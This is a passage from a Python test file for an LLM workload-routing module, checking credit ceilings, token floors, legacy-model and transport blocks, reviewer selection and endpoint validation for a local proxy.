        framework_version_pin="promptfoo==0.127.0",
        repo_entrypoint="scripts/run_promptfoo_live.py",
        description="Heavy stress workload for cumulative credits-only ceiling test.",
        pool_kind=PoolKind.BANKED_API,
        transport=TransportMode.DIRECT_API_KEY,
        provider=VendorFamily.GOOGLE,
        model="gemini-4-neon",
        preferred_pool_id="WSL-G01",
        failover_pool_ids=("WSL-G05",),
        estimated_input_tokens=8000,
        max_output_tokens=4096,
        runs_per_day=40,
    )
    second_workload = FrameworkWorkloadSpec.model_validate(
        {**heavy_workload.model_dump(), "workload_id": "w36-heavy-neon-stress-2"}
    )
    with pytest.raises(NoEligibleLivePoolError):
        build_routing_plan(registry=registry, workloads=(heavy_workload, second_workload))

    with pytest.raises(PowerRouterError, match="Duplicate workload_id"):
        build_routing_plan(registry=registry, workloads=(heavy_workload, heavy_workload))

    expanded = _replace_pool(
        registry,
        "WSL-G05",
        status=PoolStatus.LIVE_VERIFIED,
        last_verified_http_status=200,
        credit_balance_usd=Decimal("400.00"),
        verified_at_utc=FRESH_TS,
    )
    plan = build_routing_plan(registry=expanded, workloads=(heavy_workload, second_workload))
    routes = {r["workload_id"]: r for r in plan["framework_routing_matrix"]}
    assert routes["w36-heavy-neon-stress-test"]["selected_pool_id"] == "WSL-G01"
    assert routes["w36-heavy-neon-stress-2"]["selected_pool_id"] == "WSL-G05"


def test_mirrors_cannot_starve_active_workloads_and_unknown_pool_id_fails_closed() -> None:
    reg = _replace_pool(_fresh_registry(), "OMNI-GEMINI-5X", status=PoolStatus.INVALID_KEY)
    heavy_mirror = FrameworkWorkloadSpec(
        workload_id="w36-google-heavy-mirror",
        framework="promptfoo",
        framework_version_pin="promptfoo==0.127.0",
        repo_entrypoint="scripts/run_promptfoo_live.py",
        description="Heavy mirror placed first in input list.",
        pool_kind=PoolKind.BANKED_API,
        transport=TransportMode.DIRECT_API_KEY,
        provider=VendorFamily.GOOGLE,
        model="gemini-4-neon",
        preferred_pool_id="WSL-G01",
        estimated_input_tokens=8000,
        max_output_tokens=4096,
        runs_per_day=40,
        is_cross_family_mirror=True,
    )
    active_wl = FrameworkWorkloadSpec.model_validate(
        {
            **heavy_mirror.model_dump(),
            "workload_id": "w36-google-heavy-active",
            "is_cross_family_mirror": False,
        }
    )
    plan = build_routing_plan(registry=reg, workloads=(heavy_mirror, active_wl))
    assert plan["framework_routing_matrix"][0]["workload_id"] == "w36-google-heavy-active"
    assert (
        plan["cross_family_mirror_workloads"][0]["outcome"]
        == RouteOutcome.DEFERRED_NO_LIVE_POOL.value
    )

    typo_wl = FrameworkWorkloadSpec.model_validate(
        {**active_wl.model_dump(), "preferred_pool_id": "WSL-G99-TYPO"}
    )
    with pytest.raises(PowerRouterError, match="unknown pool_id"):
        route_workload(typo_wl, reg)


# --- 7. Wave 35 Gemini-4 Thinking Floor & Zero Legacy Models --------------------------------


@pytest.mark.parametrize(
    "model_variant",
    [
        "gemini-4-neon",
        "gemini-4-hydrogen",
        "gemini-4-carbon",
        "gemini-4-neon-xhigh",
        " GEMINI-4-NEON ",
        "models/gemini-4-neon",
        "google/gemini-4-neon",
        "google:gemini-4-neon",
        "google:gemini-4-hydrogen:thinking",
        "gemini-4-neon@001",
        "gemini-4-neon:latest",
        "google/gemini-4-neon:free",
        "gemini-4-neon/v1",
        "gemini-4-neon:embedding",
        "tunedModels/tier0-ft-1",
    ],
)
def test_gemini4_thinking_token_floor_blocks_below_4096_and_8192(model_variant: str) -> None:
    assert (
        required_gemini4_min_output_tokens(model_variant) == GEMINI4_SINGLE_CASE_MIN_OUTPUT_TOKENS
    )
    assert (
        required_gemini4_min_output_tokens(model_variant, is_multi_symbol_synthesis=True)
        == GEMINI4_MULTI_SYMBOL_MIN_OUTPUT_TOKENS
    )
    for bad_single in (0, 64, 512, 1024, 1920, 4095):
        with pytest.raises(ThinkingTokenFloorError, match="4096"):
            validate_gemini4_thinking_floor(model_variant, max_output_tokens=bad_single)
    assert validate_gemini4_thinking_floor(model_variant, max_output_tokens=4096) == 4096
    for bad_multi in (1024, 4096, 8191):
        with pytest.raises(ThinkingTokenFloorError, match="8192"):
            validate_gemini4_thinking_floor(
                model_variant, max_output_tokens=bad_multi, is_multi_symbol_synthesis=True
            )
    assert (
        validate_gemini4_thinking_floor(
            model_variant, max_output_tokens=8192, is_multi_symbol_synthesis=True
        )
        == 8192
    )


@pytest.mark.parametrize(
    "embedding_variant",
    ["gemini-embedding-2", "google/gemini-embedding-2", "models/gemini-embedding-2"],
)
def test_gemini_embedding_2_requires_zero_output_tokens_and_explicit_3072_dims(
    embedding_variant: str,
) -> None:
    assert (
        validate_gemini4_thinking_floor(
            embedding_variant, max_output_tokens=0, embedding_dimensions=3072
        )
        == 0
    )
    with pytest.raises(ThinkingTokenFloorError, match="explicit embedding_dimensions=3072"):
        validate_gemini4_thinking_floor(
            embedding_variant, max_output_tokens=0, embedding_dimensions=None
        )


@pytest.mark.parametrize(
    "legacy_model",
    [
        "gemini-3.5-flash-lite",
        "gemini-3.8-flash",
        "google/gemini-3-pro",
        "gemini-exp-1206",
        "gemini-flash-latest",
        "gemini-embedding-001",
        "gpt-6.2",
        "gpt-6.2-codex",
        "gpt-5",
        "gpt-5.4",
        "gpt-4o",
        "chatgpt-4o-latest",
        "gpt-35-turbo",
        "o3",
        "claude-3-5-sonnet",
        "anthropic.claude-3-5-sonnet-20240620-v1:0",
        "us.anthropic.claude-sonnet-4-20250514-v1:0",
        "claude-4-sonnet",
        "anthropic/claude-opus-4-6",
        "opus-4",
        "sonnet-4",
        "haiku-4",
    ],
)
def test_zero_legacy_models_hard_blocked(legacy_model: str) -> None:
    with pytest.raises(LegacyModelBlockedError, match="Legacy model"):
        validate_no_legacy_model(legacy_model)


@pytest.mark.parametrize("bad_slash", ["/", "///", " / / "])
def test_normalize_model_identifier_rejects_slash_only_without_index_error(bad_slash: str) -> None:
    with pytest.raises(PowerRouterError, match="no non-empty path segments"):
        normalize_model_identifier(bad_slash)


@pytest.mark.parametrize(
    "bad_transport",
    ["litellm", "lite-llm", "LITE_LLM", "omniroute", "omni-route", "http://127.0.0.1:20128/v1"],
)
def test_litellm_and_omniroute_transports_hard_blocked(bad_transport: str) -> None:
    with pytest.raises(ForbiddenTransportError):
        validate_transport_policy(
            transport=bad_transport,
            pool_kind=PoolKind.BANKED_API,
            provider=VendorFamily.GOOGLE,
            endpoint="https://generativelanguage.googleapis.com",
        )


# --- 8. Fable-Only <= 50% Policy, Mandatory Registry Clamp & Opus 5.5 Independence ----------


def test_fable_only_50pct_policy_and_mandatory_registry_clamp() -> None:
    validate_fable_policy("claude-fable-5-2", fable_weekly_pct=Decimal("49.9"))
    for blocked_pct in (Decimal("50.0"), Decimal("50.1"), Decimal("100.0")):
        with pytest.raises(FablePolicyViolationError, match="<=50%"):
            validate_fable_policy("claude-fable-5-2", fable_weekly_pct=blocked_pct)
    validate_fable_policy(
        "claude-opus-5-5", fable_weekly_pct=Decimal("100.0"), opus_weekly_pct=Decimal("78.0")
    )

    registry = _fresh_registry()
    opus_seat = registry.get("MAC-CLAUDE-OPUS-55")
    fable_seat = registry.get("MAC-CLAUDE-FABLE-52")
    assert (
        evaluate_seat_model_eligibility(
            opus_seat, "claude-opus-5-5", registry=registry, as_of_utc=FRESH_TS
        )
        == "claude-opus-5-5"
    )

    # R3 P2 #8: BANKED_API pool rejected by evaluate_seat_model_eligibility!
    with pytest.raises(ForbiddenTransportError, match="subscription/promo seats only"):
        evaluate_seat_model_eligibility(
            registry.get("WSL-G01"), "gemini-4-neon", as_of_utc=FRESH_TS
        )

    # R3 P2 #5: evaluating Fable without registry fails closed (never defaults registry pct to 0)!
    reset_fable_35 = PoolSpec.model_validate(
        {
            **fable_seat.model_dump(),
            "status": PoolStatus.LIVE_VERIFIED,
            "weekly_used_pct": Decimal("35.0"),
            "verified_at_utc": FRESH_TS,
        }
    )
    with pytest.raises(FablePolicyViolationError, match="requires `registry`"):
        evaluate_seat_model_eligibility(reset_fable_35, "claude-fable-5-2", as_of_utc=FRESH_TS)

    # With registry where that Fable seat is at 35%, interactive Fable succeeds!
    reset_reg = _replace_pool(
        registry,
        "MAC-CLAUDE-FABLE-52",
        status=PoolStatus.LIVE_VERIFIED,
        weekly_used_pct=Decimal("35.0"),
        verified_at_utc=FRESH_TS,
    )
    assert (
        evaluate_seat_model_eligibility(
            reset_reg.get("MAC-CLAUDE-FABLE-52"),
            "claude-fable-5-2",
            registry=reset_reg,
            as_of_utc=FRESH_TS,
        )
        == "claude-fable-5-2"
    )

    # With a second distinct Fable seat at 20% while primary is at 100%, registry max blocks!
    second_fable = PoolSpec.model_validate(
        {
            **fable_seat.model_dump(),
            "pool_id": "MAC-CLAUDE-FABLE-52-B",
            "seat_label": "alt-fable-seat-b",
            "cli_profile_prefix": "CLAUDE_SEAT_LABEL=alt-fable-seat-b",
            "status": PoolStatus.LIVE_VERIFIED,
            "weekly_used_pct": Decimal("20.0"),
            "verified_at_utc": FRESH_TS,
        }
    )
    multi_fable_reg = PoolRegistry(
        as_of_utc=FRESH_TS, as_of_source="explicit_replay", pools=(second_fable, *registry.pools)
    )
    with pytest.raises(FablePolicyViolationError, match="<=50%"):
        evaluate_seat_model_eligibility(
            second_fable, "claude-fable-5-2", registry=multi_fable_reg, as_of_utc=FRESH_TS
        )


# --- 9. Opposite-Family Reviewer, ROUND_DOWN Budget & Credential Binding --------------------


def test_reviewer_selection_round_down_budget_credential_binding_and_self_cert_refusal() -> None:
    registry = _fresh_registry()
    g_rev = select_opposite_family_reviewer("google", registry)
    assert g_rev.reviewer_family == VendorFamily.ANTHROPIC
    assert g_rev.pool_id == "MAC-CLAUDE-OPUS-55"
    assert g_rev.model == "claude-opus-5-5"
    assert "CLAUDE_SEAT_LABEL=a82bf756" in g_rev.cli_review_hint

    a_rev = select_opposite_family_reviewer("anthropic", registry)
    assert a_rev.reviewer_family == VendorFamily.GOOGLE
    assert a_rev.pool_id == "MAC-AGY-ULTRA"
    assert a_rev.required_min_output_tokens == 4096

    # R3 P2 #3: banked reviewer rounds remaining daily budget DOWN (20.00 - 3.65124 = 16.34876
    # -> 16.34, NEVER rounded up to 16.35!) and skips non-default GEMINI_API_KEY_5 pool!
    banked_rev = select_opposite_family_reviewer(
        "anthropic",
        [registry.get("WSL-G01")],
        allow_subscription_seats=False,
        allow_promo_seats=False,
        allow_banked_api=True,
        as_of_utc=FRESH_TS,
        allocated_daily_by_pool={"WSL-G01": Decimal("3.65124")},
        allocated_monthly_by_pool={"WSL-G01": Decimal("113.18844")},
    )
    assert banked_rev.pool_id == "WSL-G01"
    assert "--daily-budget-usd 16.34" in banked_rev.cli_review_hint
    assert "TIER0_GEMINI4_MIN_OUTPUT_TOKENS" not in banked_rev.cli_review_hint

    g05_live = PoolSpec.model_validate(
        {
            **registry.get("WSL-G05").model_dump(),
            "status": PoolStatus.LIVE_VERIFIED,
            "last_verified_http_status": 200,
            "credit_balance_usd": Decimal("400.00"),
            "verified_at_utc": FRESH_TS,
        }
    )
    with pytest.raises(OppositeFamilyReviewUnavailableError):
        select_opposite_family_reviewer(
            "anthropic",
            [g05_live],
            allow_subscription_seats=False,
            allow_promo_seats=False,
            allow_banked_api=True,
            as_of_utc=FRESH_TS,
        )

    # Promo seat failover uses its distinct CLAUDE_CONFIG_DIR prefix!
    exhausted_opus = _replace_pool(
        registry,
        "MAC-CLAUDE-OPUS-55",
        status=PoolStatus.QUOTA_EXHAUSTED,
        weekly_used_pct=Decimal("100.0"),
    )
    promo_rev = select_opposite_family_reviewer(
        "google", exhausted_opus, preferred_families=["anthropic"]
    )
    assert promo_rev.pool_id == "WSL-ULTRA-CLAUDE-DUET-PROMO"
    assert "CLAUDE_CONFIG_DIR=~/.claude-wsl-duet-promo" in promo_rev.cli_review_hint


# --- 10. Full Wave 37 13-Key Live Routing Plan, 0 Deferred & 3-Lab JEV Ensemble -------------


def test_dec17_w37_live_routing_plan_routes_all_18_workloads_zero_deferred_and_3lab_jev() -> None:
    plan = build_routing_plan(as_of_utc=FRESH_TS)
    validate_routing_plan(plan)
    assert plan["framework_coverage"]["expected_count"] == 9
    assert plan["framework_coverage"]["routed_count"] == 9
    assert plan["framework_coverage"]["all_nine_frameworks_covered"] is True
    assert set(plan["framework_coverage"]["routed_frameworks"]) == set(CANONICAL_SOTA_FRAMEWORKS)

    assert plan["totals"]["total_workloads_count"] == 18
    assert plan["totals"]["routed_workloads_count"] == 18
    assert plan["totals"]["active_workloads_count"] == 12
    assert plan["totals"]["active_mirror_workloads_count"] == 6
    assert plan["totals"]["deferred_mirror_workloads_count"] == 0
    assert plan["totals"]["total_card_spend_usd"] == "0.00"

    inv = plan["pool_inventory_summary"]
    assert inv["omniroute_active_api_key_total"] == 13
    assert inv["omniroute_active_keys_by_provider"] == {"google": 5, "openai": 6, "anthropic": 2}
    assert inv["live_banked_pool_ids"] == [
        "OMNI-GEMINI-5X",
        "OMNI-OPENAI-6X",
        "OMNI-ANTHROPIC-2X",
        "WSL-G01",
    ]

    assert list(plan["pool_budget_summary"]) == [
        "OMNI-ANTHROPIC-2X",
        "OMNI-GEMINI-5X",
        "OMNI-OPENAI-6X",
        "WSL-G01",
    ]
    omni_g = plan["pool_budget_summary"]["OMNI-GEMINI-5X"]
    assert omni_g["usable_credit_usd"] == "1668.36"
    assert omni_g["coupled_projected_monthly_usd"] == "113.18844"
    assert omni_g["remaining_usable_credit_usd"] == "1555.17156"
    assert omni_g["within_credits_only_ceiling"] is True
    assert omni_g["card_spend_usd"] == "0.00"

    g01 = plan["pool_budget_summary"]["WSL-G01"]
    assert g01["usable_credit_usd"] == "168.36"
    assert g01["projected_daily_usd"] == "0.51408"
    assert g01["projected_30d_usd"] == "15.42240"
    assert g01["projected_monthly_usd"] == "15.93648"
    assert Decimal(g01["projected_daily_usd"]) <= WSL_G01_ACTIVE_DAILY_TARGET_USD
    assert g01["within_daily_target_ceiling"] is True
    assert g01["card_spend_usd"] == "0.00"

    # Prove automatic failover from stale direct-fnox pools to live OmniRoute pools!
    mirrors = {r["workload_id"]: r for r in plan["cross_family_mirror_workloads"]}
    assert mirrors["w36-promptfoo-adversarial-openai-mirror"]["outcome"] == "ROUTED_FAILOVER"
    assert mirrors["w36-promptfoo-adversarial-openai-mirror"]["selected_pool_id"] == (
        "OMNI-OPENAI-6X"
    )
    assert mirrors["w36-promptfoo-adversarial-openai-mirror"]["skipped_pools"][0]["pool_id"] == (
        "WSL-O01"
    )
    assert mirrors["w36-promptfoo-adversarial-openai-mirror"]["skipped_pools"][0]["status"] == (
        "INVALID_KEY"
    )
    assert mirrors["w36-promptfoo-adversarial-openai-mirror"]["omniroute_model_slug"] == (
        "openai/gpt-6.3-astra"
    )

    assert mirrors["w36-promptfoo-pr-eval-anthropic-mirror"]["outcome"] == "ROUTED_FAILOVER"
    assert mirrors["w36-promptfoo-pr-eval-anthropic-mirror"]["selected_pool_id"] == (
        "OMNI-ANTHROPIC-2X"
    )
    assert mirrors["w36-promptfoo-pr-eval-anthropic-mirror"]["skipped_pools"][0]["status"] == (
        "ZERO_CREDIT_BALANCE"
    )
    assert mirrors["w36-promptfoo-pr-eval-anthropic-mirror"]["omniroute_model_slug"] == (
        "anthropic/claude-opus-5-5"
    )

    assert mirrors["w36-dspy-catalyst-anthropic-mirror"]["selected_pool_id"] == "OMNI-ANTHROPIC-2X"
    assert mirrors["w36-dspy-catalyst-anthropic-mirror"]["omniroute_model_slug"] == (
        "anthropic/claude-haiku-5-5"
    )

    # Verify 3-Lab ADR-0048 JEV Frontier Ensemble!
    jev = plan["adr0048_jev_frontier_ensemble"]
    assert jev["strict_3lab_frontier_ready"] is True
    assert jev["legs_routed_count"] == 3
    assert jev["fable_used"] is False
    assert jev["card_spend_usd"] == "0.00"
    assert jev["frugal_anthropic_fallback_slug"] == "anthropic/claude-haiku-5-5"
    assert jev["legs"]["google"]["omniroute_model_slug"] == "gemini/gemini-4-hydrogen"
    assert jev["legs"]["google"]["max_output_tokens"] >= 4096
    assert jev["legs"]["openai"]["omniroute_model_slug"] == "openai/gpt-6.3-astra"
    assert jev["legs"]["openai"]["max_output_tokens"] >= 4096
    assert jev["legs"]["anthropic"]["omniroute_model_slug"] == "anthropic/claude-opus-5-5"
    assert jev["legs"]["anthropic"]["max_output_tokens"] >= 4096
    assert jev["legs"]["anthropic"]["required_thinking_token_floor"] == 4096

    with localcontext(Context(prec=4, rounding=ROUND_DOWN)):
        plan_under_hostile_ctx = build_routing_plan(as_of_utc=FRESH_TS)
    assert plan_under_hostile_ctx["manifest_sha256"] == plan["manifest_sha256"]


# --- 10B. Wave 37 `omniroute-direct` Contract, Opus 5.5 >=4096 Floor & Shared-Credit Locks --


def test_wave37_omniroute_direct_api_key_only_allowed_and_fail_closed_blocks() -> None:
    # ALLOWED: loopback http://127.0.0.1:20128/v1 strictly for paid API-key frontier slugs!
    for slug, vendor in APPROVED_OMNIROUTE_MODEL_SLUGS.items():
        assert (
            validate_transport_policy(
                transport=TransportMode.OMNIROUTE_DIRECT,
                pool_kind=PoolKind.BANKED_API,
                provider=vendor,
                endpoint=OMNIROUTE_DIRECT_ENDPOINT,
                auth_type="apikey",
                omniroute_emergency_fallback=False,
                combo_routing_permitted=False,
                model=slug,
            )
            == TransportMode.OMNIROUTE_DIRECT
        )
        parsed_vendor, leaf = validate_omniroute_model_slug(slug, provider=vendor)
        assert parsed_vendor == vendor
        assert format_omniroute_model_slug(vendor, leaf) == slug

    # HARD-BLOCKED: combo/*, auto/*, free/OAuth namespaces, legacy models, Fable!
    for forbidden_slug in (
        "combo/best-reasoning",
        "COMBO/default",
        "auto/smart",
        "openai/auto/best-reasoning",
        "dva/claude-opus-5-5",
        "devin-cli-agentic/gpt-6.3-astra",
        "aihorde/llama",
        "cfp/model",
        "cloudflare-playground/model",
        "ddgw/model",
        "veoaifree-web/model",
        "minimax-code/model",
        "uncloseai/model",
        "oauth/claude-opus-5-5",
        "openrouter/gemini-4-neon",
        "litellm/gemini-4-neon",
    ):
        with pytest.raises(ForbiddenTransportError):
            validate_omniroute_model_slug(forbidden_slug)

    for legacy_slug in (
        "gemini/gemini-3.5-flash-lite",
        "gemini/gemini-3-pro-image-preview",
        "gemini/gemini-embedding-001",
        "gemini/gemini-embedding-2-preview",
        "openai/gpt-6.2-codex",
        "openai/gpt-5",
        "openai/dall-e-3",
        "openai/text-embedding-ada-002",
        "openai/whisper-1",
        "anthropic/claude-opus-4-6",
        "anthropic/claude-3-5-sonnet",
    ):
        with pytest.raises(LegacyModelBlockedError):
            validate_omniroute_model_slug(legacy_slug)

    for fable_slug in ("anthropic/claude-fable-5-2", "anthropic/claude-fable-5-2-high"):
        with pytest.raises(FablePolicyViolationError):
            validate_omniroute_model_slug(fable_slug)

    # HARD-BLOCKED: non-loopback hosts, broker ports, combo paths, userinfo, query, wrong scheme!
    for bad_endpoint in (
        "http://0.0.0.0:20128/v1",
        "http://localhost:20128/v1",
        "http://[::1]:20128/v1",
        "http://192.168.1.50:20128/v1",
        "http://10.0.0.5:20128/v1",
        "https://omniroute.example.com:20128/v1",
        "https://127.0.0.1:20128/v1",
        "http://127.0.0.1:20128",
        "http://127.0.0.1:20128/api/providers",
        "http://127.0.0.1:20128/v1/",
        "http://127.0.0.1:20128/v1/combos",
        "http://127.0.0.1:20128/combo/default",
        "http://127.0.0.1:20128/v1?foo=bar",
        "http://user:pass@127.0.0.1:20128/v1",
        "http://127.0.0.1:4001/v1",
        "http://127.0.0.1:7496/v1",
        "http://127.0.0.1:20129/v1",
    ):
        with pytest.raises(ForbiddenTransportError):
            validate_transport_policy(
                transport=TransportMode.OMNIROUTE_DIRECT,
                pool_kind=PoolKind.BANKED_API,
                provider=VendorFamily.OPENAI,
                endpoint=bad_endpoint,
                auth_type="apikey",
            )
    with pytest.raises(ForbiddenTransportError, match="Unsupported provider"):
        validate_transport_policy(
            transport=TransportMode.DIRECT_API_KEY,
            pool_kind=PoolKind.BANKED_API,
            provider="bogus_vendor",
            endpoint="https://api.openai.com/v1",
            auth_type="apikey",
        )
    # Opus P1-3: unproven OmniRoute slugs rejected fail-closed!
    for unproven_slug in ("anthropic/claude-sonnet-5-5", "gemini/gemini-4-carbon"):
        with pytest.raises(
            ForbiddenTransportError, match="not an exact admitted non-combo frontier slug"
        ):
            validate_omniroute_model_slug(unproven_slug)
    with pytest.raises(PowerRouterError, match="url_secret_query_param"):
        validate_transport_policy(
            transport=TransportMode.OMNIROUTE_DIRECT,
            pool_kind=PoolKind.BANKED_API,
            provider=VendorFamily.OPENAI,
            endpoint="http://127.0.0.1:20128/v1?api_key=abc",
            auth_type="apikey",
        )

    # HARD-BLOCKED: consumer OAuth seats proxied via :20128 or missing auth_type="apikey"!
    for seat_kind in (PoolKind.SUBSCRIPTION_SEAT, PoolKind.PROMO_CREDIT_SEAT):
        with pytest.raises(ForbiddenTransportError):
            validate_transport_policy(
                transport=TransportMode.OMNIROUTE_DIRECT,
                pool_kind=seat_kind,
                provider=VendorFamily.ANTHROPIC,
                endpoint=OMNIROUTE_DIRECT_ENDPOINT,
                auth_type="native_oauth",
            )
    for bad_auth in (None, "native_oauth", "oauth", "subscription"):
        with pytest.raises(ForbiddenTransportError, match="auth_type='apikey'"):
            validate_transport_policy(
                transport=TransportMode.OMNIROUTE_DIRECT,
                pool_kind=PoolKind.BANKED_API,
                provider=VendorFamily.GOOGLE,
                endpoint=OMNIROUTE_DIRECT_ENDPOINT,
                auth_type=bad_auth,
            )

    # HARD-BLOCKED: emergency fallback, combo_routing_permitted, forbidden env flags in commands!
    with pytest.raises(ForbiddenTransportError, match="omniroute_emergency_fallback"):
        validate_transport_policy(
            transport=TransportMode.OMNIROUTE_DIRECT,
            pool_kind=PoolKind.BANKED_API,
            provider=VendorFamily.GOOGLE,
            endpoint=OMNIROUTE_DIRECT_ENDPOINT,
            auth_type="apikey",
            omniroute_emergency_fallback=True,
        )
    with pytest.raises(ForbiddenTransportError, match="combo_routing_permitted"):
        validate_transport_policy(
            transport=TransportMode.OMNIROUTE_DIRECT,
            pool_kind=PoolKind.BANKED_API,
            provider=VendorFamily.GOOGLE,
            endpoint=OMNIROUTE_DIRECT_ENDPOINT,
            auth_type="apikey",
            combo_routing_permitted=True,
        )
    for bad_cmd in (
        "OMNIROUTE_EMERGENCY_FALLBACK=true uv run python evals/x.py",
        "OMNIROUTE_EMERGENCY_FALLBACK=1 uv run python evals/x.py",
        "OMNIROUTE_USE_OAUTH=1 uv run python evals/x.py",
        "uv run python evals/x.py --model combo/best",
        "uv run python evals/x.py --model=combo/best",
        "OMNIROUTE_BASE_URL=http://192.168.1.50:20128/v1 uv run python evals/x.py",
        "OMNIROUTE_BASE_URL=http://127.0.0.1:20128/v1/combos uv run python evals/x.py",
    ):
        with pytest.raises(ForbiddenTransportError):
            validate_transport_policy(
                transport=TransportMode.OMNIROUTE_DIRECT,
                pool_kind=PoolKind.BANKED_API,
                provider=VendorFamily.GOOGLE,
                endpoint=OMNIROUTE_DIRECT_ENDPOINT,
                auth_type="apikey",
                command_template=bad_cmd,
            )


def test_wave37_opus55_multisymbol_4096_floor_and_multi_key_coupled_credits() -> None:
    # Wave 37 live empirical proof: 1300 truncated claude-opus-5-5 at finish=length after 500
    # adaptive reasoning tokens -> multi-symbol/batch JSON MUST require >= 4096 on Opus & Haiku!
    for variant in (
        "claude-opus-5-5",
        "anthropic/claude-opus-5-5",
        "claude-opus-5-5-high",
        "claude-haiku-5-5",
        "anthropic/claude-haiku-5-5",
    ):
        assert required_opus55_min_output_tokens(variant) == 0
        assert (
            required_opus55_min_output_tokens(variant, is_multi_symbol_synthesis=True)
            == OPUS55_MULTI_SYMBOL_MIN_OUTPUT_TOKENS
        )
        assert (
            required_model_min_output_tokens(variant, is_batch=True)
            == OPUS55_MULTI_SYMBOL_MIN_OUTPUT_TOKENS
        )
        for too_small in (256, 1024, 1300, 2048, 4095):
            with pytest.raises(ThinkingTokenFloorError, match="4096"):
                validate_thinking_token_floor(
                    variant, max_output_tokens=too_small, is_multi_symbol_synthesis=True
                )
        assert (
            validate_thinking_token_floor(
                variant, max_output_tokens=4096, is_multi_symbol_synthesis=True
            )
            == 4096
        )
        with pytest.raises(ThinkingTokenFloorError, match="65536"):
            validate_thinking_token_floor(variant, max_output_tokens=65_537)

    # Multi-key safety floor ($25/key) & duplicate OmniRoute pool/key custody fail closed!
    reg = _fresh_registry()
    with pytest.raises(CreditsCeilingExceededError, match="125.00"):
        PoolSpec.model_validate(
            {**reg.get("OMNI-GEMINI-5X").model_dump(), "safety_floor_usd": Decimal("124.99")}
        )
    with pytest.raises(CreditsCeilingExceededError, match="150.00"):
        PoolSpec.model_validate(
            {**reg.get("OMNI-OPENAI-6X").model_dump(), "safety_floor_usd": Decimal("149.99")}
        )
    with pytest.raises(CreditsCeilingExceededError, match="50.00"):
        PoolSpec.model_validate(
            {**reg.get("OMNI-ANTHROPIC-2X").model_dump(), "safety_floor_usd": Decimal("49.99")}
        )
    with pytest.raises(CreditsCeilingExceededError, match="pool_ledger_required"):
        PoolSpec.model_validate(
            {**reg.get("OMNI-OPENAI-6X").model_dump(), "pool_ledger_required": False}
        )

    # Coupled shared-credit ceiling prevents double-spending WSL-G01 inside OMNI-GEMINI-5X!
    tight_reg = _replace_pool(
        reg,
        "OMNI-GEMINI-5X",
        credit_balance_usd=Decimal("225.00"),
        monthly_cap_usd=Decimal("120.00"),
        recorded_month_spend_usd=Decimal("0.00"),
    )  # usable = 100.00 total shared across WSL-G01 + OMNI-GEMINI-5X!
    wl_direct = FrameworkWorkloadSpec(
        workload_id="w37-coupled-direct-g01",
        framework="google-genai",
        framework_version_pin="google-genai==2.34.0",
        repo_entrypoint="evals/genai_meter_receipt.py",
        description="Direct WSL-G01 workload consuming ~$75/mo.",
        pool_kind=PoolKind.BANKED_API,
        transport=TransportMode.DIRECT_API_KEY,
        provider=VendorFamily.GOOGLE,
        model="gemini-4-neon",
        preferred_pool_id="WSL-G01",
        allow_dynamic_failover=False,
        estimated_input_tokens=4000,
        max_output_tokens=4096,
        runs_per_day=33,  # 0.07344 * 33 * 31 = $75.12912/mo
    )
    wl_omni = FrameworkWorkloadSpec(
        workload_id="w37-coupled-omni-g5x",
        framework="promptfoo",
        framework_version_pin="promptfoo==0.127.0",
        repo_entrypoint="scripts/run_promptfoo_live.py",
        description="OmniRoute workload attempting another ~$45/mo (total > $100 shared cap).",
        pool_kind=PoolKind.BANKED_API,
        transport=TransportMode.OMNIROUTE_DIRECT,
        provider=VendorFamily.GOOGLE,
        model="gemini-4-neon",
        preferred_pool_id="OMNI-GEMINI-5X",
        allow_dynamic_failover=False,
        estimated_input_tokens=4000,
        max_output_tokens=4096,
        runs_per_day=20,  # 0.07344 * 20 * 31 = $45.53280/mo -> coupled $120.66 > $100.00!
    )
    with pytest.raises(NoEligibleLivePoolError):
        build_routing_plan(registry=tight_reg, workloads=(wl_direct, wl_omni))
    # Opus P2-18: reversed order (OMNI allocated first, then member WSL-G01) also fails closed!
    with pytest.raises(NoEligibleLivePoolError):
        build_routing_plan(registry=tight_reg, workloads=(wl_omni, wl_direct))

    # Opus P1-1: omitting a direct pool that binds an active omniroute_key_name fails closed!
    with pytest.raises(PowerRouterError, match="missing from shared_credit_member_pool_ids"):
        _replace_pool(reg, "OMNI-GEMINI-5X", shared_credit_member_pool_ids=("WSL-G01",))

    # Opus P1-1: flipping WSL-G05 live still enforces OMNI-GEMINI-5X shared credit ceiling!
    tight_g05_reg = _replace_pool(
        tight_reg,
        "WSL-G05",
        status=PoolStatus.LIVE_VERIFIED,
        last_verified_http_status=200,
        credit_balance_usd=Decimal("200.00"),
        verified_at_utc=FRESH_TS,
    )
    wl_g05 = FrameworkWorkloadSpec.model_validate(
        {
            **wl_direct.model_dump(),
            "workload_id": "w37-coupled-direct-g05",
            "preferred_pool_id": "WSL-G05",
        }
    )
    with pytest.raises(NoEligibleLivePoolError):
        build_routing_plan(registry=tight_g05_reg, workloads=(wl_omni, wl_g05))

    # Opus P1-2: PAUSED_CAP / QUOTA_EXHAUSTED / ZERO_CREDIT_BALANCE on OMNI-GEMINI-5X blocks
    # member WSL-G01 fail-closed (no shared-pot bypass); INVALID_KEY preserves direct escape hatch!
    for exhaustion_status in (
        PoolStatus.PAUSED_CAP,
        PoolStatus.QUOTA_EXHAUSTED,
        PoolStatus.ZERO_CREDIT_BALANCE,
    ):
        blocked_reg = _replace_pool(reg, "OMNI-GEMINI-5X", status=exhaustion_status)
        with pytest.raises(NoEligibleLivePoolError, match="blocked fail-closed"):
            route_workload(wl_direct, blocked_reg)

    # Opus P1-2: stale LIVE_VERIFIED OMNI-GEMINI-5X still enforces container ledger ceiling on G01!
    stale_tight_reg = _replace_pool(
        tight_reg,
        "OMNI-GEMINI-5X",
        verified_at_utc="2026-12-10T00:00:00Z",
        credit_balance_usd=Decimal("195.00"),
        monthly_cap_usd=Decimal("50.00"),  # usable = $50 < $75.12912 -> blocks WSL-G01!
    )
    with pytest.raises(NoEligibleLivePoolError, match="Pool OMNI-GEMINI-5X credits-only ceiling"):
        route_workload(wl_direct, stale_tight_reg)

    # Opus P2-5: coupled recorded_day_spend_usd sums container + member ledgers!
    coupled_day_reg = _replace_pool(
        _replace_pool(reg, "OMNI-GEMINI-5X", recorded_day_spend_usd=Decimal("85.00")),
        "WSL-G01",
        recorded_day_spend_usd=Decimal("15.00"),
    )
    with pytest.raises(NoEligibleLivePoolError, match="daily cap exceeded"):
        route_workload(wl_omni, coupled_day_reg)

    # Opus P2-6 & P2-8: member balance > live container balance and non-API-key Omni env rejected!
    with pytest.raises(PowerRouterError, match="exceeds container"):
        _replace_pool(
            reg,
            "OMNI-GEMINI-5X",
